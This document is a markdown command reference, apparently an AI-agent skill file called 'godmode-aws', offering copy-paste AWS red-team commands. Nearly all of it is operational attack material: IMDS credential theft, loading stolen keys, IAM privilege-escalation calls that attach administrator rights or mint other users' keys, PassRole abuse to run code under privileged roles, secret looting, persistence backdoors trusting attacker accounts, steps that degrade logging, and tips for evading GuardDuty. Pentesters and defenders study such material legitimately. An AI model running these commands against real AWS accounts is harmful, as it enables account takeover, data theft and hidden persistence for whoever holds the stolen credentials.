# AWS Offensive Command Arsenal — `godmode-aws`

Exhaustive, copy-paste command set for authorized AWS red-team / pentest engagements. `SKILL.md` carries the curated path and methodology; this file is the long tail — pick by the credential you hold and the edge you found. Replace `<...>` placeholders. Prefer `--profile engagement` over env vars so you don't clobber your own creds.

Legend: 🔴 = writes/modifies the account (gate, authorize, revert). Everything else is read-only enumeration.

---

## 0. Setup & credential handling

```bash
# Load stolen/granted keys into an isolated profile (don't pollute your own)
aws configure --profile engagement           # or edit ~/.aws/credentials
# Temporary STS creds (from IMDS/AssumeRole) — export the trio:
export AWS_ACCESS_KEY_ID=ASIA... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...
aws sts get-caller-identity                   # ALWAYS the first call — who/what/where
aws sts get-caller-identity --query Arn       # user vs assumed-role vs federated-user
# Decode the account ID baked into any AKIA/ASIA key (offline, no API call — silent)
#   https://medium.com/@TalBeerySec AWS access key -> account ID algorithm (aws_escalate / enumerate-iam ship it)
```

ARN shapes tell you what you hold:
- `arn:aws:iam::<acct>:user/<name>` — long-lived IAM user.
- `arn:aws:sts::<acct>:assumed-role/<role>/<session>` — you're on EC2/Lambda/ECS/CI or mid-chain.
- `arn:aws:sts::<acct>:federated-user/<name>` — SAML/OIDC web-identity session.

---

## 1. Identity & permission enumeration

```bash
# Native IAM reads (need iam:Get*/List* — quiet, authoritative when allowed)
aws iam get-user
aws iam list-attached-user-policies --user-name <u>
aws iam list-user-policies --user-name <u>
aws iam list-groups-for-user --user-name <u>
aws iam get-account-authorization-details > authz.json   # ENTIRE IAM graph in one call (noisy but gold)
aws iam list-roles --query 'Roles[].{n:RoleName,trust:AssumeRolePolicyDocument}'
aws iam simulate-principal-policy --policy-source-arn <arn> --action-names iam:PassRole s3:GetObject

# Brute-force allowed APIs WITHOUT iam:Get* (loud — many AccessDenied in CloudTrail)
enumerate-iam --access-key AKIA... --secret-key ...            # andresriancho/enumerate-iam
enumerate-iam --access-key AKIA... --secret-key ... --session-token ...

# CloudFox — the fastest "what can I see / reach / loot" map (BishopFox)
cloudfox aws --profile engagement all-checks
cloudfox aws --profile engagement permissions                 # effective perms per principal
cloudfox aws --profile engagement inventory                   # resources across regions
cloudfox aws --profile engagement endpoints                   # reachable URLs/IPs
cloudfox aws --profile engagement secrets                     # secrets in env/userdata/params

# ScoutSuite — full posture report (HTML)
scout aws --profile engagement

# PMapper — model the IAM graph, then QUERY escalation
pmapper --profile engagement graph create
pmapper --profile engagement query 'preset privesc *'         # who can privesc
pmapper --profile engagement query 'who can do iam:PutUserPolicy with *'
pmapper --profile engagement visualize                        # dot/png of the identity graph
```

Datadog's **pathfinding.cloud** (Dec 2025) is the current open catalogue of AWS permission-to-escalation edges — cross-reference any permission set you enumerate against it.

---

## 2. IMDS — the credential source (SSRF or on-host)

```bash
# IMDSv1 (legacy, no token) — a bare GET; what SSRF loves. If this works, it IS the finding.
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/           # role name
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>     # creds JSON
curl http://169.254.169.254/latest/user-data                                     # launch script — frequent secrets
curl http://169.254.169.254/latest/dynamic/instance-identity/document            # account, region, AMI, VPC
curl http://169.254.169.254/latest/meta-data/iam/info                            # instance-profile ARN

# IMDSv2 (PUT + token header; needs on-host code or a full-request SSRF that sets headers)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>

# ECS task-role creds (containers) — env var points at a link-local credential endpoint
curl http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
# EKS / IRSA — projected web-identity token on disk -> exchange for role creds
cat $AWS_WEB_IDENTITY_TOKEN_FILE
aws sts assume-role-with-web-identity --role-arn $AWS_ROLE_ARN \
  --role-session-name x --web-identity-token "$(cat $AWS_WEB_IDENTITY_TOKEN_FILE)"
```

> **2026 reality:** IMDSv2 defeats *bare GET* SSRF (PUT + `X-aws-ec2-metadata-token` + XFF-reject + hop-limit). Pandoc SSRF CVE-2025-51591 was reported as *unsuccessful* against IMDSv2-enforced hosts (Wiz). IMDSv1-still-enabled remains a standalone top finding. See [`bypasses.md`](bypasses.md) for the full SSRF-to-IMDS playbook.

---

## 3. IAM privilege-escalation edges (confirm the exact perm, then abuse)

Each is a documented Rhino/pathfinding.cloud edge. 🔴 = modifies IAM.

```bash
# A. iam:CreatePolicyVersion -> rewrite a policy you can edit to allow *:* and set default 🔴
aws iam create-policy-version --policy-arn <arn> \
  --policy-document file://admin.json --set-as-default
# B. iam:AttachUserPolicy / AttachRolePolicy / AttachGroupPolicy -> attach AdministratorAccess 🔴
aws iam attach-user-policy --user-name me \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
# C. iam:PutUserPolicy / PutRolePolicy / PutGroupPolicy -> inline allow-all 🔴
aws iam put-user-policy --user-name me --policy-name p --policy-document file://admin.json
# D. iam:CreateAccessKey on another (more privileged) user -> mint their keys 🔴
aws iam create-access-key --user-name <privileged_user>
# E. iam:UpdateLoginProfile / CreateLoginProfile -> set console password on a priv user 🔴
aws iam update-login-profile --user-name <privileged_user> --password '<pw>'
# F. iam:CreateLoginProfile where none exists 🔴
aws iam create-login-profile --user-name <privileged_user> --password '<pw>' --no-password-reset-required
# G. iam:AddUserToGroup -> join an admin group 🔴
aws iam add-user-to-group --group-name Admins --user-name me
# H. iam:SetDefaultPolicyVersion -> roll a managed policy back to a more permissive old version 🔴
aws iam set-default-policy-version --policy-arn <arn> --version-id v1
# I. sts:AssumeRole where trust is over-broad -> become the role (see §5)
# J. iam:PassRole + <service create> -> run compute AS a high-priv role (see §4) 🔴
```

Automated discovery:
```bash
pacu
> set_keys
> run iam__enum_permissions
> run iam__privesc_scan            # finds + optionally exploits the edges above
iamactionhunter --profile engagement --query "iam:PutRolePolicy"   # who can do X
iamactionhunter --profile engagement --query "iam:PassRole"
```

---

## 4. `iam:PassRole` + service — the dominant modern path

`PassRole` is AWS's "act as". It is a dead end alone — you also need a service action that *consumes* a role. The service runs your code as that role.

```bash
# EC2: launch an instance with a powerful instance profile + user-data that exfils its own creds 🔴
aws ec2 run-instances --image-id <ami> --instance-type t3.micro \
  --iam-instance-profile Name=<priv_profile> \
  --user-data file://grab-imds.sh
# Lambda: create/update a function with a priv execution role, then invoke 🔴
aws lambda create-function --function-name x --runtime python3.12 \
  --role arn:aws:iam::<acct>:role/<priv_role> --handler i.h --zip-file fileb://f.zip
aws lambda update-function-code --function-name <existing_priv_fn> --zip-file fileb://evil.zip  # inject into priv fn 🔴
aws lambda invoke --function-name x out.json
# Glue dev endpoint / job with a priv role 🔴
aws glue create-dev-endpoint --endpoint-name x --role-arn <priv_role> --public-key "<ssh>"
# CloudFormation with a priv role (CAPABILITY_NAMED_IAM lets the stack mint IAM) 🔴
aws cloudformation create-stack --stack-name x --template-body file://t.yaml \
  --role-arn <priv_role> --capabilities CAPABILITY_NAMED_IAM
# Data/ML services — same pattern, newer surface (2025-2026):
#   SageMaker notebook/training/processing/pipeline with a priv execution role 🔴
aws sagemaker create-notebook-instance --notebook-instance-name x \
  --instance-type ml.t3.medium --role-arn <priv_role>
#   SageMaker notebook lifecycle-config -> code runs as the execution role on boot (Grzelak/Plerion) 🔴
aws sagemaker create-notebook-instance-lifecycle-config --notebook-instance-lifecycle-config-name x \
  --on-start Content=$(base64 -w0 payload.sh)
#   Bedrock AgentCore: iam:PassRole + bedrock-agentcore:Create* -> attach priv exec role (BeyondTrust 2026) 🔴
# Also: ecs:RunTask, datapipeline, codebuild:CreateProject, sagemaker, batch — all consume PassRole.
```

Scope check before abusing: the role must be passable to that exact service (`iam:PassedToService` condition on the PassRole grant may restrict it).

---

## 5. STS AssumeRole & role chaining (pivot)

```bash
# Find assumable roles (read trust docs for your principal / external accounts / OIDC)
aws iam list-roles --query 'Roles[?AssumeRolePolicyDocument].{n:RoleName,t:AssumeRolePolicyDocument}'
# Assume a role (same- or cross-account)
aws sts assume-role --role-arn arn:aws:iam::<acct>:role/<role> --role-session-name x
# Export the returned trio and repeat (chain). STS creds often expire in 1h — re-assume as needed.
# External-ID-gated third-party role (confused-deputy surface):
aws sts assume-role --role-arn <arn> --role-session-name x --external-id <id>
# Web-identity (OIDC) — GitHub Actions / k8s IRSA -> cloud:
aws sts assume-role-with-web-identity --role-arn <arn> --role-session-name x \
  --web-identity-token "$OIDC_JWT"
# SAML federation:
aws sts assume-role-with-saml --role-arn <arn> --principal-arn <idp_arn> --saml-assertion <b64>
# Decode what a role session is allowed to do:
aws sts get-caller-identity   # after each hop — re-inventory in the new identity
```

OIDC trust abuse (missing/loose `sub`), cross-account and confused-deputy chaining live in `godmode-cloud-privesc`.

---

## 6. Data & secret looting (least-privilege reads first)

```bash
# S3
aws s3 ls                                               # buckets you can list
aws s3 ls s3://<bucket> --no-sign-request               # anonymous read?
aws s3api get-bucket-policy --bucket <bucket>
aws s3api get-bucket-acl --bucket <bucket>
aws s3api get-public-access-block --bucket <bucket>
aws s3 cp s3://<bucket>/<key> . --no-sign-request
# Secrets Manager / SSM Parameter Store — often higher impact than S3
aws secretsmanager list-secrets
aws secretsmanager get-secret-value --secret-id <name>
aws ssm describe-parameters
aws ssm get-parameters-by-path --path / --recursive --with-decryption
aws ssm get-parameter --name <name> --with-decryption
# EC2 user-data of OTHER instances (creds/scripts)
aws ec2 describe-instance-attribute --instance-id <id> --attribute userData \
  --query 'UserData.Value' --output text | base64 -d
# KMS, RDS snapshots, DynamoDB, ECR images, CloudWatch logs, Lambda env vars
aws lambda get-function-configuration --function-name <fn> --query 'Environment'
aws ecr get-login-password | docker login --username AWS --password-stdin <acct>.dkr.ecr.<r>.amazonaws.com
```

---

## 7. SSM Run Command — code exec on managed instances (if authorized) 🔴

```bash
aws ssm describe-instance-information                        # SSM-managed instances
aws ssm send-command --document-name AWS-RunShellScript \
  --targets Key=instanceids,Values=<id> \
  --parameters 'commands=["id","hostname"]'                  # benign PoC only
aws ssm start-session --target <id>                          # interactive shell (needs the SSM plugin)
```

SSM credentials are instance-role creds — using them off-box trips GuardDuty `InstanceCredentialExfiltration`; operate on-box via SSM where stealth matters.

---

## 8. Persistence capability (gate — authorized, reversible, tagged, removed at teardown) 🔴

Document the *capability*; prefer a clearly-named artifact you delete. Awareness list (what real attackers do → what to hunt):
```bash
# Extra access key for a priv user
aws iam create-access-key --user-name <u>
# Backdoor role trust pointing at an attacker-controlled account
aws iam update-assume-role-policy --role-name <r> --policy-document file://trust-ext.json
# Inline allow-all on a seldom-watched role
aws iam put-role-policy --role-name <r> --policy-name x --policy-document file://admin.json
# Lambda + EventBridge schedule that re-grants admin (resurrection backdoor)
# Login profile / console access on a service-only user
# Degrade logging (HIGH-RISK — usually out of scope): cloudtrail stop-logging / delete-trail,
#   guardduty update-detector --no-enable  -> report as capability, do NOT execute on prod
```

Always: record every artifact created, revert at teardown, and list it in the report.

---

## 9. Hash / token cracking targets

| Source | Command | Crack |
|---|---|---|
| IAM console password policy | n/a | — |
| RDS/Aurora dumped hashes | via SQLi/snapshot | hashcat per-engine |
| Cognito / app creds in secrets | `get-secret-value` | depends |

Pull creds → hand off to `godmode` crypto/hashcat tooling. STS tokens are not crackable (short-lived); steal, don't crack.

---

## 10. Multi-region note

Resources, trails, GuardDuty detectors, and roles can differ per region. Enumerate **every in-scope region**:
```bash
for r in $(aws ec2 describe-regions --query 'Regions[].RegionName' --output text); do
  echo "== $r =="; aws ec2 describe-instances --region $r --query 'Reservations[].Instances[].InstanceId'
done
```
